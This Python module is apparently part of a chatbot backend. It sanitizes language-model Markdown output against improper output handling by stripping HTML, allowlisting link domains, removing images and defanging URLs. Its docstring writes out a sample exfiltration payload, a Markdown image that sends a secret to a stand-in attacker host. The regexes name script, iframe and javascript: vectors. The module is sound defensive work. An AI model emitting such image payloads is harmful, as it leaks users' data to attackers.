"""Improper output handling (OWASP LLM05): the model's text is untrusted input
for whatever renders or stores it.

The chat renders Markdown (react-markdown + GFM) and the same text is stored
in conversations and may be shown by other clients. `sanitize_markdown()`
enforces the output contract before anything leaves the backend:

- raw HTML is removed (script/style/iframe blocks entirely, other tags keep
  their text) - no stored XSS even in a client that renders HTML;
- links: only http(s)/mailto, only to allowlisted domains or domains that
  appear in the evidence (the academy's own documents); others keep their
  text and lose the URL. javascript:/data:/vbscript: links are dropped;
- images are removed (a Markdown image is a zero-click request: the classic
  exfiltration channel `![](https://evil.example/?q=<secret>)`);
- bare URLs to unknown domains are defanged (example[.]com) so GFM does not
  turn them into clickable links;
- control / bidi / invisible characters are removed;
- the answer is limited to GUARDRAILS_MAX_OUTPUT_CHARS (cut at a sentence end);
- an empty answer is replaced by a safe fallback.
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field
from urllib.parse import urlparse

from support_system.guardrails.text import is_persian, persian_ratio, strip_invisible

_RE_DANGEROUS_BLOCK = re.compile(r"<\s*(script|style|iframe|object|embed|svg|math|template|noscript)\b[^>]*>.*?<\s*/\s*\1\s*>", re.I | re.S)
_RE_DANGEROUS_OPEN = re.compile(r"<\s*(script|style|iframe|object|embed|svg|math|template|noscript|link|meta|base|form|input)\b[^>]*/?>", re.I)
_RE_TAG = re.compile(r"</?\s*[a-zA-Z][a-zA-Z0-9-]*(\s+[^<>]*?)?\s*/?>")
_RE_EVENT_ATTR = re.compile(r"\son[a-z]+\s*=", re.I)
_RE_MD_IMAGE = re.compile(r"!\[([^\]]*)\]\(\s*<?([^)\s>]*)>?(?:\s+\"[^\"]*\")?\s*\)")
_RE_MD_LINK = re.compile(r"(?<!!)\[([^\]]+)\]\(\s*<?([^)\s>]*)>?(?:\s+\"[^\"]*\")?\s*\)")
_RE_REF_DEF = re.compile(r"^\s*\[[^\]]+\]:\s*(\S+).*$", re.M)
_RE_AUTOLINK = re.compile(r"<((?:https?|ftp|mailto|javascript|data|vbscript):[^>\s]+)>", re.I)
_RE_BARE_URL = re.compile(r"(?<![\w(\[/])((?:https?://|www\.)[^\s<>()\[\]\"']+)", re.I)
_SAFE_SCHEMES = {"http", "https", "mailto"}

FALLBACK = (
    "متأسفانه در حال حاضر امکان ارائه پاسخ مطمئن وجود ندارد. درخواست شما ثبت شد و همکاران ما بررسی می‌کنند.\n\n"
    "Sorry, a reliable answer could not be produced right now. Your request was recorded and the team will review it."
)


@dataclass
class OutputCheck:
    text: str
    issues: dict[str, int] = field(default_factory=dict)
    removed: list[str] = field(default_factory=list)
    language_mismatch: bool = False
    truncated: bool = False

    @property
    def changed(self) -> bool:
        return bool(self.issues)

    def to_dict(self) -> dict:
        return {
            "issues": self.issues,
            "removed": [r[:150] for r in self.removed[:10]],
            "language_mismatch": self.language_mismatch,
            "truncated": self.truncated,
        }


def _domain(url: str) -> str:
    try:
        host = urlparse(url if "://" in url else f"http://{url}").hostname or ""
    except ValueError:
        return ""
    return host.lower().removeprefix("www.")


def _allowed(url: str, allowed_domains: set[str]) -> bool:
    try:
        scheme = urlparse(url).scheme.lower()
    except ValueError:
        return False
    if url.startswith(("#", "/")) and not url.startswith("//"):
        return True  # in-page / same-site relative link
    if scheme not in _SAFE_SCHEMES:
        return False
    if scheme == "mailto":
        return url.split("@")[-1].lower() in allowed_domains
    host = _domain(url)
    return any(host == d or host.endswith("." + d) for d in allowed_domains)


def domains_in(texts: list[str]) -> set[str]:
    """Domains that the evidence itself mentions (e.g. the academy's support site)."""
    out: set[str] = set()
    for t in texts:
        for m in _RE_BARE_URL.finditer(t or ""):
            d = _domain(m.group(1))
            if d:
                out.add(d)
        for m in re.finditer(r"[\w.+-]+@([\w-]+\.[\w.-]+)", t or ""):
            out.add(m.group(1).lower())
    return out


def _defang(url: str) -> str:
    return url.replace("http://", "hxxp://").replace("https://", "hxxps://").replace(".", "[.]")


def sanitize_markdown(
    text: str,
    allowed_domains: set[str] | frozenset[str] = frozenset(),
    allow_images: bool = False,
    max_chars: int = 6000,
    user_message: str = "",
) -> OutputCheck:
    issues: dict[str, int] = {}
    removed: list[str] = []

    def note(kind: str, what: str = "") -> None:
        issues[kind] = issues.get(kind, 0) + 1
        if what:
            removed.append(what)

    allowed = {d.lower().removeprefix("www.") for d in allowed_domains if d}
    out = text or ""

    clean = strip_invisible(out)
    if clean != out:
        note("invisible_chars")
    out = clean

    # 1) HTML
    for m in _RE_DANGEROUS_BLOCK.finditer(out):
        note("html_dangerous", m.group(0))
    out = _RE_DANGEROUS_BLOCK.sub("", out)
    for m in _RE_DANGEROUS_OPEN.finditer(out):
        note("html_dangerous", m.group(0))
    out = _RE_DANGEROUS_OPEN.sub("", out)
    if _RE_EVENT_ATTR.search(out):
        note("html_event_handler")

    def strip_tag(m: re.Match) -> str:
        tag = m.group(0)
        if re.fullmatch(r"<\s*br\s*/?\s*>", tag, re.I):
            return "\n"
        note("html_tag", tag)
        return ""

    out = _RE_TAG.sub(strip_tag, out)

    # 2) images (zero-click exfiltration)
    def image(m: re.Match) -> str:
        url = m.group(2)
        if allow_images and _allowed(url, allowed):
            return m.group(0)
        note("image_removed", url)
        return f"[تصویر: {m.group(1)}]" if m.group(1).strip() else ""

    out = _RE_MD_IMAGE.sub(image, out)

    # 3) links
    def link(m: re.Match) -> str:
        label, url = m.group(1), m.group(2)
        if _allowed(url, allowed):
            return m.group(0)
        scheme = (urlparse(url).scheme or "").lower() if url else ""
        note("unsafe_link" if scheme and scheme not in _SAFE_SCHEMES else "unknown_link", url)
        return label

    out = _RE_MD_LINK.sub(link, out)

    def autolink(m: re.Match) -> str:
        url = m.group(1)
        if _allowed(url, allowed):
            return m.group(0)
        note("unsafe_link", url)
        return _defang(url) if url.lower().startswith(("http", "ftp")) else ""

    out = _RE_AUTOLINK.sub(autolink, out)

    def ref_def(m: re.Match) -> str:
        if _allowed(m.group(1), allowed):
            return m.group(0)
        note("unknown_link", m.group(1))
        return ""

    out = _RE_REF_DEF.sub(ref_def, out)

    def bare(m: re.Match) -> str:
        url = m.group(1)
        full = url if "://" in url else f"https://{url}"
        if _allowed(full, allowed):
            return url
        note("unknown_url", url)
        return _defang(url)

    out = _RE_BARE_URL.sub(bare, out)

    # 4) length
    truncated = False
    if len(out) > max_chars:
        cut = out[:max_chars]
        end = max(cut.rfind(c) for c in (".", "؟", "!", "\n", "。"))
        out = (cut[: end + 1] if end > max_chars * 0.6 else cut).rstrip() + "\n\n…"
        truncated = True
        note("truncated")

    # 5) empty
    out = re.sub(r"\n{4,}", "\n\n\n", out).strip()
    if not out:
        note("empty_output")
        out = FALLBACK

    # 6) language contract: "answer in the SAME LANGUAGE as the student's message"
    mismatch = False
    if user_message and len(out) > 80:
        if is_persian(user_message) and persian_ratio(out) < 0.2:
            mismatch = True
        elif not is_persian(user_message) and persian_ratio(user_message) < 0.1 and persian_ratio(out) > 0.8:
            mismatch = True
        if mismatch:
            issues["language_mismatch"] = 1

    return OutputCheck(text=out, issues=issues, removed=removed, language_mismatch=mismatch, truncated=truncated)
